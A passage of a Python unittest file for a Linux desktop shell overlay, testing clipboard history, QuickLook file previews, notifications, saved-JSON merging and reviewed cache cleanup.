            self.assertEqual(self.value(*keys), wanted, keys)
        run = load(REPO / "overlay/calculator/engine.py", "calculator_engine").Evaluator().run
        self.assertEqual([int(run(text)) for text in ("0x0F", "0b0101", "1e05", "0o017", "0010")], [15, 5, 100000, 15, 10])


class DesktopKeys(unittest.TestCase):
    """The icon that an arrow key or a typed name selects."""
    # Columns count from the right edge.
    CELLS = {"a": (0, 0), "b": (0, 1), "c": (0, 3), "d": (1, 0), "e": (2, 2)}

    def ask(self, expression):
        cells = {name: {"col": col, "row": row} for name, (col, row) in self.CELLS.items()}
        return js("DesktopGrid.js", expression.replace("CELLS", json.dumps(cells)), folder=REPO / "overlay/ui/desktop")

    def test_arrows(self):
        moves = {("a", 0, 1): "b", ("b", 0, 1): "c", ("c", 0, -1): "b", ("a", 1, 0): "d", ("d", 1, 0): "e", ("d", -1, 0): "a",
                 ("c", 1, 0): "e", ("a", 0, -1): None, ("e", 1, 0): None, ("", 0, 1): "a", ("gone", 1, 0): "a"}
        calls = ",".join(f"neighbour(CELLS,{json.dumps(name)},{across},{down})" for name, across, down in moves)
        self.assertEqual(self.ask(f"[{calls}]"), list(moves.values()))

    def test_typed_name(self):
        names = json.dumps(["Zoo", "\u00c1rbol.txt", "Notes.txt", "notes 2.txt"])
        typed = {"n": "notes 2.txt", "notes.": "Notes.txt", "AR": "\u00c1rbol.txt", "b": "notes 2.txt", "zz": "Zoo"}
        calls = ",".join(f"named({names},{json.dumps(text)})" for text in typed)
        self.assertEqual(self.ask(f"[{calls},named([],'a')]"), list(typed.values()) + [None])


class ClipboardHistory(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.home = Path(folder.name)
        self.tool = load(REPO / "overlay/tools/clipboard-history.py", "clipboard_history")
        self.store = self.tool.Store(self.home)
        self.store.config.parent.mkdir(parents=True)
        self.store.config.write_text(json.dumps({"spotlight": {"clipboard": {"maxEntries": 3, "retentionMinutes": 30}}}))

    def copy(self, text, age=0):
        # By its text and with a time of its own: the clock of files may stand still for some milliseconds.
        self.store.execute("store", payload=(text.encode(), "text/plain", "app"))
        path = next(p for p in self.store.folder.glob("*.txt") if p.read_text() == text)
        self.copies = getattr(self, "copies", 0) + 1
        then = time.time() - age * 60 - 5 + self.copies / 10
        os.utime(path, (then, then))
        return path

    def shown(self):
        return [row["preview"] for row in self.store.execute("list")]

    def pin(self, path):
        items = json.loads(self.store.meta.read_text())
        items[str(path)]["pinned"] = True
        self.store.meta.write_text(json.dumps(items))

    def test_a_pinned_entry_stays(self):
        kept = self.copy("kept", age=600)
        self.pin(kept)
        self.copy("gone", age=600)
        for text in ("a", "b", "c", "d"):
            self.copy(text)
        self.assertEqual(sorted(self.shown()), ["b", "c", "d", "kept"])
        self.store.execute("clear")
        self.assertEqual((self.shown(), kept.exists()), ([], True))

    def test_a_damaged_state_does_not_stop_it(self):
        kept = self.copy("before")
        self.store.meta.write_text('{"half')
        self.copy("after")
        self.assertEqual(sorted(self.shown()), ["after", "before"])
        self.assertTrue(kept.exists())
        self.assertEqual(self.store.meta.with_suffix(".broken").read_text(), '{"half')

    def kind(self, *types):
        def output(command, **_):
            return "\n".join(types).encode() if "--list-types" in command else b"\x89PNG\r\n\x1a\n" if "image/png" in command else b"text"
        with mock.patch.object(self.tool.subprocess, "check_output", output), mock.patch.object(self.tool, "active_window", dict), \
                mock.patch.object(self.tool.sys, "stdin", mock.Mock(buffer=mock.Mock(read=lambda: b"x"))):
            return self.tool.capture()[1]

    def test_what_is_kept_of_a_selection(self):
        self.assertEqual(self.kind("image/png", "text/plain", "text/rtf"), "text/plain", "cells of a sheet")
        self.assertEqual(self.kind("application/x-openoffice-embed-source-xml;windows_formatetc", "image/png", "text/plain;charset=utf-8"), "text/plain;charset=utf-8")
        self.assertEqual(self.kind("text/html", "image/png"), "image/png")
        self.assertEqual(self.kind("image/png", "text/plain"), "image/png")
        self.assertEqual(self.kind("image/png", "text/rtf"), "image/png")


class QuickLook(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = Path(folder.name)
        self.backend = load(REPO / "overlay/quicklook/backend.py", "quicklook_backend")
        self.backend.application_name = lambda mime: ""

    def show(self, name, data):
        (self.folder / name).write_bytes(data)
        return self.backend.describe(str(self.folder / name))

    def test_a_failed_program_is_not_quoted(self):
        failed = lambda *command: self.backend.said(subprocess.CalledProcessError(1, command))
        self.assertEqual([failed("pdfinfo", "/a/secret plan.pdf"), failed("ffmpeg", "-i", "/a"), self.backend.said(subprocess.TimeoutExpired(["pdftoppm", "/a"], 20)), self.backend.said(ValueError("No."))],
                         ["This PDF is locked or damaged.", "The file could not be changed.", "This took too long.", "No."])

    def test_text_of_any_age(self):
        self.assertEqual(self.show("a.txt", "Ñandú".encode("utf-16"))["text"], "Ñandú")
        self.assertEqual(self.show("b.txt", "Ñandú €\r\n".encode("cp1252"))["text"], "Ñandú €\r\n")
        self.assertEqual(self.show("c.txt", "\ufeffÑandú".encode())["text"], "Ñandú")
        self.assertEqual(self.show("d", b"\x7fELF\x02\x01\x00\x00")["kind"], "binary")
        self.assertEqual(self.show("e", bytes([1, 2, 200]))["kind"], "binary")
        self.assertEqual(self.show("f.txt", b"")["kind"], "text")
        long = self.show("long.txt", b"x" + "ñ".encode() * self.backend.MAX_TEXT)
        self.assertEqual(long["kind"], "text")
        self.assertIn("truncated", long["text"][-60:])

    def test_typescript_is_no_film(self):
        self.assertEqual(self.show("a.ts", b"export const a = 1\n")["kind"], "text")
        for number, text in enumerate((b"/** Get the user */\n" * 20, b"GRAPH = 1\n", b"G", b"")):
            self.assertEqual(self.show(f"c{number}.ts", text)["kind"], "text", text)
        packet = b"\x47" + bytes(187)
        self.assertEqual(self.show("b.ts", packet * 3)["kind"], "video")
        self.assertEqual(self.show("b.m2ts", (bytes(4) + packet) * 3)["kind"], "video")
        self.assertEqual(self.show("e.MTS", (bytes(4) + packet) * 3)["kind"], "video")
        self.assertEqual(self.show("d.ts", (bytes(4) + packet) * 3)["kind"], "video")

    def test_a_pipe_does_not_wait(self):
        os.mkfifo(self.folder / "pipe.txt")
        self.assertEqual(self.backend.describe(str(self.folder / "pipe.txt"))["kind"], "info")

    def tar(self, count):
        path = self.folder / "big.tar.gz"
        with tarfile.open(path, "w:gz") as archive:
            for number in range(count):
                info = tarfile.TarInfo(f"file{number}")
                info.size = 3000
                archive.addfile(info, io.BytesIO(os.urandom(3000)))
        return str(path)

    def test_a_big_archive_does_not_hold_up_the_rest(self):
        path = self.tar(200)
        self.assertEqual(len(self.backend.describe(path)["entries"]), 200)
        clock = itertools.count()  # a second goes by at each look
        with mock.patch.object(self.backend.time, "monotonic", lambda: next(clock)):
            entries = self.backend.describe(path)["entries"]
        self.assertLess(len(entries), 200)
        self.assertEqual(entries[-1]["name"], "…")
        self.assertEqual(len(self.backend.describe(path)["entries"]), 200, "a listing that was cut short is not kept")
        asked = iter([True] * 3)
        with self.assertRaises(self.backend.Superseded):
            self.backend.describe(path, 1, lambda: next(asked, False))

    def test_a_long_document(self):
        with zipfile.ZipFile(self.folder / "a.docx", "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr("word/document.xml", "<d><p>Ñandú &amp; co</p>" + "<p>word</p>" * 300000 + "</d>")
        text = self.backend.describe(str(self.folder / "a.docx"))["text"]
        self.assertTrue(text.startswith("Ñandú & co\nword\nword\n"), text[:60])
        self.assertTrue(text.endswith("word\n… Preview truncated at 2 MiB."), text[-60:])

    def document(self, name, **files):
        with zipfile.ZipFile(self.folder / name, "w") as archive:
            for path, text in files.items():
                archive.writestr(path, text)
        return self.backend.describe(str(self.folder / name))["text"]

    def test_the_lines_of_a_document(self):
        word = ('<w:document xmlns:w="w"><w:p><w:pPr><w:tabs><w:tab/></w:tabs></w:pPr><w:r><w:t>Quick</w:t></w:r><w:r><w:t>intosh</w:t></w:r></w:p>'
                '<w:p><w:r><w:t>a</w:t><w:tab/><w:t>b</w:t><w:delText>gone</w:delText></w:r></w:p></w:document>')
        self.assertEqual(self.document("a.docx", **{"word/document.xml": word}), "Quickintosh\na\tb")
        slide = '<p:sld xmlns:p="p" xmlns:a="a"><a:p><a:r><a:t>%s</a:t></a:r></a:p></p:sld>'
        self.assertEqual(self.document("a.pptx", **{f"ppt/slides/slide{n}.xml": slide % n for n in (1, 10, 2)}), "1\n\n2\n\n10")
        o = 'xmlns:t="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:b="b"'
        self.assertEqual(self.document("a.odt", **{"content.xml": f'<o {o}><t:h>Title</t:h><t:p>a<t:s t:c="2"/>b <t:span>c</t:span>d</t:p></o>'}), "Title\na  b cd")
        self.assertEqual(self.document("a.ods", **{"content.xml": f"<o {o}><b:table-row><b:table-cell><t:p>1</t:p><t:p>2</t:p></b:table-cell><b:table-cell/><b:table-cell><t:p>3</t:p></b:table-cell></b:table-row></o>"}), "1 2\t\t3")

    def test_a_book_with_the_letters_of_html(self):
        page = "<html><head><title>x</title><style>p{}</style></head><body>\n<p>Caf&eacute;&nbsp;&amp;\n <b>c</b>o</p>\n<p>two%s</p></body></html>"
        self.assertEqual(self.document("a.epub", **{"1.xhtml": page % ""}), "Caf\u00e9\u00a0& co\ntwo")
        self.assertEqual(self.document("c.epub", **{"1.xhtml": "<body><table> <tr><td>Name</td><td>Price</td></tr></table><dl><dt>Term</dt><dd>Meaning</dd></dl><section>one</section><section>two</section><pre>a\n  b</pre></body>"}),
                         "Name\tPrice\nTerm\nMeaning\none\ntwo\na\n  b")
        self.assertEqual(self.document("b.epub", **{"1.html": page % "<br>"}).split("\n")[0].strip(), "Caf\u00e9\u00a0& co")

    def test_the_numbers_of_a_spreadsheet(self):
        strings = '<sst xmlns="s"><si><t>Name</t></si><si><r><t>To</t></r><r><t>tal</t></r><rPh><t>no</t></rPh></si></sst>'
        sheet = ('<worksheet xmlns="s"><sheetData><row><c t="s"><v>0</v></c><c t="inlineStr"><is><t>Price</t></is></c></row>'
                 '<row><c t="s"><v>1</v></c><c><f>1+1</f><v>2.5</v></c><c t="b"><v>1</v></c></row><row><c r="C3"><v>9</v></c></row></sheetData></worksheet>')
        self.assertEqual(self.document("a.xlsx", **{"xl/sharedStrings.xml": strings, "xl/worksheets/sheet1.xml": sheet}), "Name\tPrice\nTotal\t2.5\tTRUE\n\t\t9")
        self.backend.cached_description.cache_clear()
        with mock.patch.object(self.backend, "MAX_TEXT", 210):
            text = self.document("b.xlsx", **{"xl/sharedStrings.xml": strings, "xl/worksheets/sheet1.xml": sheet})
        self.assertTrue(text.startswith("Name\tPrice"), text)
        self.assertIn("truncated", text)

    def test_an_archive_that_was_not_downloaded_to_its_end(self):
        import tarfile
        for number in range(3):
            (self.folder / f"part{number}").write_bytes(os.urandom(50000))
        with tarfile.open(self.folder / "whole.tar.gz", "w:gz") as archive:
            for number in range(3):
                archive.add(self.folder / f"part{number}", f"part{number}")
        data = (self.folder / "whole.tar.gz").read_bytes()
        cut = self.show("cut.tar.gz", data[:70000])
        self.assertEqual((cut["kind"], [e["name"] for e in cut["entries"]]), ("archive", ["part0", "part1", "\u2026"]))
        self.assertEqual(self.show("bit.tar.gz", data[:30])["kind"], "binary")

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_a_huge_picture_has_no_size_but_a_preview(self):
        from PIL import Image
        Image.new("1", (40, 40)).save(self.folder / "a.png")
        with mock.patch.object(Image, "MAX_IMAGE_PIXELS", 100):
            told = self.backend.describe(str(self.folder / "a.png"))
            self.assertEqual((told["kind"], "pixelWidth" in told), ("image", False))
            self.assertRaisesRegex(ValueError, "too large", self.backend.rotate_copy, str(self.folder / "a.png"), 90)

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_a_picture_for_print_can_be_turned(self):
        from PIL import Image
        Image.new("CMYK", (4, 2)).save(self.folder / "a.jpg", icc_profile=b"for print")
        with Image.open(self.backend.rotate_copy(str(self.folder / "a.jpg"), 90)) as turned:
            self.assertEqual((turned.size, turned.mode, "icc_profile" in turned.info), ((2, 4), "RGB", False))

    @unittest.skipUnless(shutil.which("ffmpeg"), "no ffmpeg")
    def test_trim_with_a_cover(self):
        def ffmpeg(*args):
            subprocess.run(["ffmpeg", "-nostdin", "-loglevel", "error", *args], cwd=self.folder, check=True)
        def tracks(path):
            out = subprocess.run(["ffprobe", "-v", "error", "-show_entries", "stream=codec_type", "-of", "csv=p=0", path], capture_output=True, text=True, check=True)
            return sorted(out.stdout.split())
        ffmpeg("-f", "lavfi", "-i", "testsrc=s=301x301:d=0.1", "-frames:v", "1", "c.jpg")
        ffmpeg("-f", "lavfi", "-i", "sine=d=3", "a.wav")
        ffmpeg("-f", "lavfi", "-i", "testsrc=s=64x64:d=3", "-i", "a.wav", "-i", "c.jpg", "-map", "0", "-map", "1", "-map", "2", "-c:v:0", "mpeg4", "-c:v:1", "copy", "-disposition:v:1", "attached_pic", "v.mp4")
        ffmpeg("-i", "a.wav", "-i", "c.jpg", "-map", "0", "-map", "1", "-c:v", "copy", "-disposition:v", "attached_pic", "a.m4a")
        for name in ("v.mp4", "a.m4a"):
            self.assertEqual(tracks(self.backend.trim_media(str(self.folder / name), 1, 2)), ["audio", "video"], name)
        self.assertEqual(tracks(self.backend.trim_media(str(self.folder / "a.wav"), 1, 2)), ["audio"])

    def test_the_next_file_replaces_the_one_before(self):
        """Its sound went on, and its error stayed, until the answer about the next file came."""
        code = """let paths = [], index = 0, context = '', data = {}, error = '', loading = false, notice = '', requestId = 0;
let enabled = true, opened = true, desktopReturnPending, returnToDesktop, openedSnapshot, focusPending, focusSent, focusDeadline, finderPreview = false;
const desktopReturn = {stop() {}}, backgroundRefresh = {restart() {}}, GlassTracker = {snapshotSerial: 0};
function send() {} function requestFocus() {} function urlFor(p) { return 'file://' + p }
const root = {};
""" + qml("services/QuickLookState.qml", "immediateKind", "show", "inspect", "navigate") + "\nconst {show, inspect, navigate} = root;"
        self.assertEqual(run_qml(code, "(() => { show(['/a.wav', '/gone.txt', '/b.png'], 0, 'desktop'); data.application = 'x'; navigate(5); const next = [data.name, data.kind, index]; "
                                       "navigate(5); navigate(5); return [next, data.preview, index, context] })()"), [["gone.txt", "", 1], "file:///b.png", 2, "desktop"])
        sheet = (REPO / "overlay/quicklook/QuickLookWindow.qml").read_text(encoding="utf-8")
        self.assertNotIn("QuickLookState.index=", sheet)
        self.assertIn("window.indexSheet=false;QuickLookState.show(QuickLookState.paths,i,", sheet, "what the sheet shows is not there after it closes")

    def test_keys_in_the_index_sheet(self):
        code = "const root = {}, keys = ['Left', 'Right', 'Up', 'Down', 'PageUp', 'PageDown', 'Home', 'End', 'Tab'], Qt = Object.fromEntries(keys.map((k, i) => ['Key_' + k, i + 1])), QuickLookState = {paths: Array(23)};\n" \
               "const scope = {picked: 0}; with (scope) { " + qml("quicklook/QuickLookWindow.qml", "pick") + " }\n" \
               "const go = (from, ...keys) => { scope.picked = from; return keys.map(k => { root.pick(Qt['Key_' + k], 8, 2); return scope.picked }) };"
        self.assertEqual(run_qml(code, "[go(0, 'Left', 'Up', 'Right', 'Down', 'Down', 'Down'), go(15, 'Down', 'Down', 'Right', 'Up'), go(3, 'PageDown', 'PageDown', 'PageUp', 'End', 'Home'), root.pick(Qt.Key_Tab, 8, 2)]"),
                         [[0, 0, 1, 9, 17, 17], [22, 22, 22, 14], [19, 19, 3, 22, 0], False])

    def test_a_copy_beside_the_original(self):
        source = self.folder / "clip.mp4"
        source.write_bytes(b"x")
        source.chmod(0o644)
        def save():
            return Path(self.backend.saved_copy(str(source), "trimmed", ".mp4", lambda target: target.write_bytes(b"new")))
        first = save()
        self.assertEqual((first.name, first.stat().st_mode & 0o777), ("clip trimmed.mp4", 0o644))
        with mock.patch.object(self.backend.os, "link", side_effect=PermissionError(1, "FAT has no links")):
            second = save()
        self.assertEqual((second.name, second.read_bytes()), ("clip trimmed 2.mp4", b"new"))
        with mock.patch.object(self.backend.os, "link", side_effect=OSError(28, "full")), self.assertRaises(OSError):
            save()
        self.assertEqual(sorted(p.name for p in self.folder.iterdir()), ["clip trimmed 2.mp4", "clip trimmed.mp4", "clip.mp4"])

    def test_old_pictures_go(self):
        for name, days in (("old.png", 40), ("new.png", 1), ("old.txt", 40)):
            path = self.folder / name
            path.touch()
            os.utime(path, (time.time() - days * 86400,) * 2)
        self.backend.prune(self.folder)
        self.assertEqual(sorted(p.name for p in self.folder.iterdir()), ["new.png", "old.txt"])

    def test_addresses_of_the_finder(self):
        self.assertEqual(self.backend.resolved("file:///a%20b/%C3%B1(1)"), "file:///a%20b/%C3%B1%281%29", "one way to write a path")
        files = {"trash:///a": (None, "file:///t/a"), "smb://nas/b": ("/run/gvfs/b c", None), "mtp://phone/c": (None, None)}
        def new(uri):
            path, target = files.get(uri, (uri.removeprefix("file://"), None))
            return mock.Mock(get_path=lambda: path, query_info=lambda *_: mock.Mock(get_attribute_string=lambda _: target))
        gio = mock.Mock()
        gio.File.new_for_uri = new
        with mock.patch.dict(sys.modules, {"gi": mock.Mock(), "gi.repository": mock.Mock(Gio=gio)}):
            self.assertEqual([self.backend.resolved(uri) for uri in files], ["file:///t/a", "file:///run/gvfs/b%20c", "mtp://phone/c"])


class Notifications(unittest.TestCase):
    OVERLAY = REPO / "overlay"

    def test_text_of_other_programs_is_not_markup(self):
        """An <img> in it would be fetched from the internet, on the lock screen too."""
        for name, shown in (("ui/lockscreen/LockNotifications.qml", ("card.title", "card.body")), ("rosa/overlays/IslandWindow.qml", ("comet.e.app", "comet.e.summary")),
                            ("ui/topbar/statusarea/notifcenter/NotifStack.qml", ("root.appName",)), ("components/TahoeButton.qml", ("control.text",)), ("components/MarqueeText.qml", ("m.text",)),
                            ("ui/desktop/DesktopIcon.qml", ("root.fileName",)), ("ui/desktop/DesktopInfoCard.qml", ("DesktopFiles.infoTarget.name",)), ("components/glass/DesktopSnapshot.qml", ("cell.modelData.name",)),
                            ("ui/lockscreen/mac/MorphText.qml", ("ly.text",)), ("ui/lockscreen/mac/MacNowPlaying.qml", ("ln.modelData.text",))):
            text = (self.OVERLAY / name).read_text(encoding="utf-8")
            for what in shown:
                found = [m.start() for m in re.finditer(r"text: ?[^;\n]*" + re.escape(what), text)]
                self.assertTrue(found, (name, what))
                for at in found:
                    self.assertRegex(text[max(0, at - 300):at + 300], r"textFormat: ?Text\.PlainText", (name, what))

    def test_a_path_in_the_markup_of_a_body(self):
        call = lambda body: js("NotificationRouter.js", f"(extractLocalPath({{body: {json.dumps(body)}, summary: ''}}, '/home/me') || {{}}).path || ''")
        self.assertEqual(call("Saved to /home/me/Tom&amp;Jerry.png"), "/home/me/Tom&Jerry.png")
        self.assertEqual(call("Saved to /home/me/a&amp;lt;b.png"), "/home/me/a&lt;b.png")

    def test_the_island_does_not_close_what_it_showed(self):
        """An expired notification has no buttons in Notification Center either."""
        code = """let expired = []; const MessageSequence = {merge: (a, b) => a.concat([b])};
const root = {notifStack: [], lastNotifKey: '', lastNotifAt: 0, lastNotifMsgs: [], hub: {dismiss() {}, prolong() {}}, showNotif() {}};
const live = id => ({tracked: true, expire() { expired.push(id) }});
""" + qml("rosa/overlays/IslandNotices.qml", "pushNotif", "dropNotif")
        self.assertEqual(run_qml(code, "(() => { for (const n of [1, 1, 2, 3, 4, 5, 6]) root.pushNotif({app: 'a', summary: 's' + n, body: 'b', live: live(n)}); "
                                       "const shown = root.notifStack.length; root.dropNotif(); return [shown, root.notifStack.length, expired] })()"), [5, 0, []])

    def test_a_reply_being_written_stays(self):
        code = """const MessageSequence = {merge: (a, b) => a.concat([b])}; let shown = 0;
const root = {notifStack: [], notifIndex: 0, replyOn: '', lastNotifKey: '', lastNotifAt: 0, lastNotifMsgs: [], hub: {flashKind: 'notif'}, showNotif() { shown++; root.replyOn = '' }, fillNotif() { root.filled = front() + root.notifStack[root.notifIndex].count }};
const push = who => root.pushNotif({app: 'a', summary: who, body: 'b'}), front = () => root.notifStack[root.notifIndex].summary;
""" + qml("rosa/overlays/IslandNotices.qml", "pushNotif")
        self.assertEqual(run_qml(code, "(() => { push('Anna'); root.replyOn = 'eDP-1'; for (const n of [1, 2, 3, 4, 5, 6]) push('s' + n); "
                                       "return [front(), root.replyOn, shown, root.notifStack.length] })()"), ["Anna", "eDP-1", 1, 5])
        self.assertEqual(run_qml(code, "(() => { push('Anna'); push('Ben'); root.notifIndex = 1; root.replyOn = 'eDP-1'; push('Anna'); return [front(), root.replyOn, root.notifIndex, root.filled] })()"),
                         ["Anna", "eDP-1", 0, "Anna2"])
        self.assertEqual(run_qml(code, "(() => { push('Anna'); push('Ben'); return [front(), shown] })()"), ["Ben", 2])

        code = """const notices = {replyOn: 'eDP-1'}, IslandConfig = {s: () => true, on: () => true, spec: {}}, flashLife = {restart() {}};
const root = {flashKind: 'notif', stacked: 0, flashed() {}};
""" + qml("rosa/overlays/Island.qml", "flash")
        self.assertEqual(run_qml(code, "(root.flash('osd', '', '', .5), root.flashKind)"), "notif")
        self.assertEqual(run_qml(code, "(notices.replyOn = '', root.flash('osd', '', '', .5), root.flashKind)"), "osd")

    def test_no_room_for_a_picture_that_is_gone(self):
        self.assertIn("Layout.preferredHeight:visible && status!==Image.Error ? 145:0", (self.OVERLAY / "island-shelf/NotificationShelf.qml").read_text(encoding="utf-8"))

    def test_entities_in_the_shelf(self):
        self.assertIn("function plain(text){return NotifService.plainBody(text)}", (self.OVERLAY / "island-shelf/NotificationShelf.qml").read_text(encoding="utf-8"))

    def test_a_clicked_notification_is_closed(self):
        text = (self.OVERLAY / "ui/topbar/statusarea/notifcenter/NotifService.qml").read_text(encoding="utf-8")
        handler = text[text.index("function activateNotification"):text.index("id: historyEntry")]
        for route in ("if (fileTarget)", "if (target.window)", 'if (urlTarget !== "")', "if (target.entry)"):
            self.assertIn("root.dismissNotification(notification)", handler[handler.index(route):][:260], route)


    def test_a_dismissed_banner_that_loses_its_place(self):
        """A sixth banner removes the oldest, which may be on its way out: what was asked for is still done."""
        text = (self.OVERLAY / "ui/topbar/statusarea/notifcenter/NotifPopup.qml").read_text(encoding="utf-8")
        gone = text[text.index("Component.onDestruction:{"):][:400]
        self.assertIn("if(dismissAfter)NotifService.dismissSoon(notifObj)", gone)
        self.assertLess(text.index("wrap.dismissAfter=false;"), text.index("NotifService.finishPopup("), "once, not twice")


class MenuKeys(unittest.TestCase):
    def test_rows(self):
        call = lambda script: js("MenuKeys.js", script, folder=REPO / "overlay/components")
        usable = "(i => [1, 0, 1, 1][i])"
        self.assertEqual(call(f"[step(4, -1, 1, {usable}), step(4, -1, -1, {usable}), step(4, 0, 1, {usable}), step(4, 3, 1, {usable}), step(4, 2, -1, {usable}), step(4, 0, 1, i => i === 0), step(3, 1, 1, () => false), step(0, -1, 1, () => true)]"),
                         [0, 3, 2, 0, 0, 0, -1, -1])
        self.assertEqual(call("[scroll(0, 90, 20, 100), scroll(50, 30, 20, 100), scroll(50, 60, 20, 100), scroll(0, 0, 200, 100)]"), [10, 30, 50, 100])


class SavedJson(unittest.TestCase):
    def test_damage(self):
        texts = ["", "  \n", "{}", "[1]", '{"a": 1', "x"]
        self.assertEqual(js("SavedJson.js", f"{json.dumps(texts)}.map(raw => damaged(raw))"), [False, False, False, True, True, True])
        self.assertEqual(js("SavedJson.js", f"{json.dumps(texts)}.map(raw => damaged(raw, true))"), [False, False, True, False, True, True])
        self.assertEqual(js("SavedJson.js", '["null", "5"].map(raw => damaged(raw))'), [True, True])

    def test_bytes_that_are_no_text(self):
        good = "a\u00e9\u20ac\U0001f600\ufffd".encode()
        cases = [list(good), [0x63, 0xe9], [0xe9, 0x20, 0x20], [0xff], list(good[:-1])]
        self.assertEqual(js("SavedJson.js", f"{cases}.map(notText)"), [False, True, True, True, True])

    def test_a_change_made_while_the_file_loads(self):
        """What was agreed is what the file holds, or the newer value here counts as the other one's old one."""
        self.assertEqual(js("SavedJson.js", """(() => {
const isNode = v => !!v && v.node === true, disk = {a: 1, n: {x: 1}};
const mine = {a: 2, n: {node: true, x: 5}};
adopt(mine, snapshot(mine, disk, isNode, true), disk, isNode);
return mine; })()"""), {"a": 2, "n": {"node": True, "x": 5}})

    def test_two_programs_keep_each_others_changes(self):
        """`mine` has a node (what a JsonObject is in QML) under n. The other side changed b, n.y and m."""
        self.assertEqual(js("SavedJson.js", """(() => {
const isNode = v => !!v && v.node === true;
const shape = {a: 1, b: 1, l: [], m: {k: 1, j: 2}, n: {x: 1, y: 1}, gone: 1};
const mine = {a: 1, b: 1, l: [], m: {j: 2, k: 1}, n: {node: true, x: 1, y: 1}};
const base = snapshot(mine, shape, isNode);
mine.a = 2; mine.n.x = 5; mine.l = [3];
adopt(mine, base, {a: 1, b: 9, l: [], m: {k: 1, j: 3}, n: {x: 1, y: 8}, gone: 4}, isNode);
adopt(mine, {}, {a: 0}, isNode); adopt(mine, base, null, isNode); adopt(mine, base, {n: 4}, isNode);
return mine; })()"""), {"a": 2, "b": 9, "l": [3], "m": {"k": 1, "j": 3}, "n": {"node": True, "x": 5, "y": 8}})

    def test_two_writes_in_the_same_moment(self):
        """The other side wrote what it had read before this one's write: only that change comes back."""
        self.assertEqual(js("SavedJson.js", """(() => {
const isNode = v => !!v && v.node === true, out = [];
const mine = {a: 1, b: 1, n: {node: true, l: ["x"], deep: {node: true, k: {node: true}}}}, one = side(mine, isNode);
const load = disk => { mine.a = disk.a; mine.b = disk.b; mine.n.l = disk.n.l; one.loaded(disk); out.push(JSON.parse(JSON.stringify([mine.a, mine.b, mine.n.l]))); };
const old = {a: 1, b: 1, n: {l: ["x"], deep: {k: {}}}};
one.loaded(old);
mine.a = 2; mine.n.l = [];
one.merge(old); one.agree(old);
load({a: 1, b: 7, n: {l: ["x"]}});               // b is the other's, a and l are lost
one.merge({a: 1, b: 7, n: {l: ["x"]}}); one.agree({});
load({a: 5, b: 1, n: {l: []}});                  // a third value is a wish, and b was never changed here
one.at -= 1000;
load({a: 1, b: 1, n: {l: ["x"]}}); mine.a = 3; one.merge(old); one.agree(old);
load(old); one.merge(old); one.agree(old);       // lost once: back again
load(old);                                       // twice: the other side means it
load({a: 1, b: 1, n: {l: ["x"]}});               // later it is one too
return out; })()"""), [[2, 7, []], [5, 1, []], [1, 1, ["x"]], [3, 1, ["x"]], [1, 1, ["x"]], [1, 1, ["x"]]])


class DamagedStores(unittest.TestCase):
    """The Python programs that keep the user's text."""
    def setUp(self):
        self.home = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.home, True)
        with_home = mock.patch.dict(os.environ, {"HOME": str(self.home), "XDG_CACHE_HOME": str(self.home / ".cache"), "XDG_STATE_HOME": str(self.home / "state")})
        with_home.start()
        self.addCleanup(with_home.stop)

    def test_the_notes_of_the_calculator(self):
        engine = load(REPO / "overlay/calculator/engine.py", "calculator_engine")
        path = self.home / "state/quickintosh/calculator.json"
        path.parent.mkdir(parents=True)
        path.write_text('{"notes": "rent 800')
        one = engine.Engine()
        one.record("1+1", "2")
        self.assertEqual(json.loads(path.read_text())["history"][0]["result"], "2")
        self.assertEqual(Path(f"{path}.broken").read_text(), '{"notes": "rent 800')

    def test_the_shell_folder_is_no_rubbish(self):
        cleanup = load(REPO / "overlay/island-shelf/cleanup_ops.py", "cleanup_ops").CleanupOperations()
        home = self.home.resolve()
        cleanup.root = home / "state"
        for name in ("quickshell", "quickintosh", "thumbnails"):
            (home / ".cache" / name).mkdir(parents=True)
            (home / ".cache" / name / "file").write_text("x")
        with mock.patch.dict(os.environ, {"HOME": str(home), "XDG_CACHE_HOME": str(home / ".cache")}):
            review = cleanup.cleanup_review({"scopes": ["cache"]})
            self.assertEqual([Path(row["path"]).name for row in review["items"]], ["thumbnails"])
            # Approved for every week by an older version.
            shell = home / ".cache/quickshell"
            info = shell.lstat()
            (cleanup.root / "cleanup-schedule.json").write_text(json.dumps({"enabled": True, "next": 0, "paths": [
                {"path": str(shell), "scope": "cache", "device": info.st_dev, "inode": info.st_ino}]}))
            with mock.patch("subprocess.run") as run:
                self.assertEqual(cleanup.cleanup_tick(time.time() + 30 * 86400)["last"]["skipped"], [str(shell)])
                run.assert_not_called()

    def test_what_changed_since_the_review_stays(self):
        cleanup = load(REPO / "overlay/island-shelf/cleanup_ops.py", "cleanup_ops").CleanupOperations()
        home = self.home.resolve()
        cleanup.root = home / "state"
        for name in ("one", "two"):
            (home / ".cache" / name).mkdir(parents=True)
            (home / ".cache" / name / "file").write_text("x")
        with mock.patch.dict(os.environ, {"HOME": str(home), "XDG_CACHE_HOME": str(home / ".cache")}):
            review = cleanup.cleanup_review({"scopes": ["cache"]})
            paths = {Path(row["path"]).name: row["path"] for row in review["items"]}
            (home / ".cache/two/file").write_text("changed")
            clean = lambda *names: cleanup.cleanup_apply({"token": review["token"], "paths": [paths[name] for name in names], "confirmed": True})
            with mock.patch("subprocess.run") as run:
                with self.assertRaises(ValueError):
                    clean("two")
                run.assert_not_called()
                self.assertEqual(clean("one", "two")["failed"], [paths["two"]])
            self.assertEqual([call.args[0][-1] for call in run.call_args_list], [paths["one"]])

    def test_a_cache_in_use_is_not_old(self):
        cleanup = load(REPO / "overlay/island-shelf/cleanup_ops.py", "cleanup_ops").CleanupOperations()
        file = self.home / "model"
        file.write_text("x")
        now = time.time()
        os.utime(file, (now, now - 90 * 86400))
        self.assertGreater(cleanup.cleanup_snapshot(self.home, time.monotonic() + 9)["newest"], now - 60)


class TrayFiles(unittest.TestCase):
    """island-shelf: the files that the tray works on."""
    def setUp(self):
        self.home = Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.home, True)
